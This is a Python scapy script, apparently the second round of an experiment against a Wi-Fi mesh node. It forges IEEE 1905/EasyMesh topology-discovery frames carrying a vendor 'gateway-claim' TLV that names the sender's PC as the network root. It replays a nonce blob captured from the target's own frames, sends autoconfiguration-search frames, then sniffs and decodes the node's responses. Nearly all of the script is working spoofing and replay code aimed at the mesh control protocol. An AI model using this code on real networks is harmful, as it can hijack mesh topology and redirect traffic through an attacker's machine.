"""Round 2: BSGS gateway-claim spoof using the REAL OUI 0b:01:97 (the one 193 uses for gateway claims),
claiming the PC's MAC as the gateway/root, unicast to 193. Also check Beryl-side first.
Decoded from 193's captured frames:
  BSGS vendor TLV: OUI(3)=0b:01:97 then nodeMAC(6) then a 20-byte hash/nonce blob.
"""
import os, sys, struct, time, datetime, glob
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
os.environ.setdefault("ProgramFiles(x86)", r"C:\Program Files (x86)")
os.environ["PATH"] = r"C:\Program Files\Npcap\W64;" + os.environ.get("PATH","")

from scapy.all import conf, Ether, Raw, sendp, sniff
from scapy.utils import wrpcap

# 0) quick Beryl-side check via SSH helper
sys.path.insert(0, os.getcwd())
try:
    from beryl_ssh import BerylSSH
    b = BerylSSH()
    rc, out, err = b.run("/opt/prplmesh/bin/prplmesh_cli -c conn_map 2>/dev/null | grep -A6 'ac:8f:a9' | head -8", timeout=20)
    print("Beryl-side 193 block NOW:\n" + (out.strip() or "(bare)"))
    b.close()
except Exception as e:
    print("beryl check skipped:", str(e)[:80])

names = list(conf.ifaces)
guid = next((n for n in names if conf.ifaces[n].name == "Ethernet 4"), None)
iobj = conf.ifaces[guid]
tf, pcm = iobj.name, iobj.mac
if pcm is None:
    import subprocess
    pcm = subprocess.run(["powershell","-Command","(Get-NetAdapter 'Ethernet 4').MacAddress"],
                        capture_output=True, text=True).stdout.strip().upper().replace(" ",":")
N193="MAC_17"; NBERYL="MAC_09"
print("iface", tf, "| PC MAC", pcm)

def h2b(m): return bytes.fromhex(m.replace(":",""))

# Grab a real 20-byte BSGS nonce blob from a captured 193 frame to reuse (most authentic)
blob = bytes.fromhex("49 da 13 74 f9 f7 d1 3f d3 f2 0a 26 20 10 47 86 64 e9 fb fa".replace(" ",""))
BSGS_OUI = bytes.fromhex("0b0197")

def bsgs_gateway_claim(root_mac, mid, fid, flags=0x80):
    """Forge the BSGS gateway-claim: OUI 0b:01:97, then a node list where root_mac is flagged as GATEWAY."""
    body  = struct.pack(">B H H B B", 0, 0x0000, mid&0xFFFF, fid, flags)  # topo-discovery mtype=0
    body += BSGS_OUI + b"\x06" + h2b(root_mac)                              # vendor TLV: OUI + len6 + root MAC
    body += blob                                                           # reuse 193's nonce blob
    return Ether(src=pcm, dst=N193) / Raw(body)

def apcfg_search(mid, fid, flags=0x80):
    """Send 193 a fresh AP_AUTOCONFIGURATION_SEARCH so it re-queries (mimics Beryl's cadence)."""
    body = struct.pack(">B H H B B", 0, 0x0007, mid&0xFFFF, fid, flags) + bytes([0xc0,0x01,0x00,0x06]) + h2b(pcm)
    return Ether(src=pcm, dst=N193) / Raw(body)

print("\n=== C: BSGS gateway-claim (OUI 0b:01:97) PC-as-gateway -> 193 (unicast) x8 ===")
for i in range(8):
    sendp(bsgs_gateway_claim(pcm, 0xE200+i, i%8), iface=tf, verbose=False)
    print("  sent bsgs gw mid=0x%04x" % (0xE200+i)); time.sleep(0.25)

print("\n=== D: AP_AUTOCONFIGURATION_SEARCH from PC -> 193 x4 (make 193 re-open) ===")
for i in range(4):
    sendp(apcfg_search(0xE300+i, i%8), iface=tf, verbose=False)
    print("  sent apcfg_search mid=0x%04x" % (0xE300+i)); time.sleep(0.25)

print("\n=== CAPTURE 25s: 193 reaction (unicast to PC, or 193 topology shift / new radio claim) ===")
ts = datetime.datetime.now().strftime("%H%M%S")
out = os.path.join(os.getcwd(), "out", "pc193_rx2_%s.pcap" % ts)
pkts = sniff(iface=tf, timeout=25, count=800)
wrpcap(out, pkts)
print("captured", len(pkts), "->", out)

MT={0:"TOPO_DISC",1:"TOPO_NOTIF",2:"TOPO_QUERY",3:"TOPO_RESP",4:"VENDOR",5:"LINKM_Q",6:"LINKM_R",7:"APCFG_SRCH",8:"APCFG_RESP"}
hits=[]
for p in pkts:
    r=bytes(p)
    if len(r)<16 or r[12:14].hex()!="893a": continue
    src,dst=p[Ether].src.lower(),p[Ether].dst.lower()
    if src==N193 and dst==pcm:      # 193 talking TO the PC (submit / answer)
        hits.append(("193->PC", p, r))
    if pcm in (dst,) and src!=N193: # someone else reacting to PC's spoof
        hits.append(("?->PC", p, r))
    # 193 changing its gateway TLV to point at PC?
    if src==N193 and h2b(pcm)[0:2] in r[14:]:
        hits.append(("193-sees-PC-mac", p, r))
print("\n=== 193 reactions ===")
if not hits:
    print("  (none yet — 193 did not address the PC or reference its MAC in 25s)")
for tag,p,r in hits[:12]:
    body=r[14:]; mt=struct.unpack(">H",body[1:3])[0]
    print("  %s %s src=%s dst=%s mid=0x%04x" % (tag, MT.get(mt,"0x%x"%mt), p[Ether].src, p[Ether].dst, struct.unpack(">H",body[3:5])[0]))
    print("      "," ".join("%02x"%x for x in body[:48]))
print("DONE")

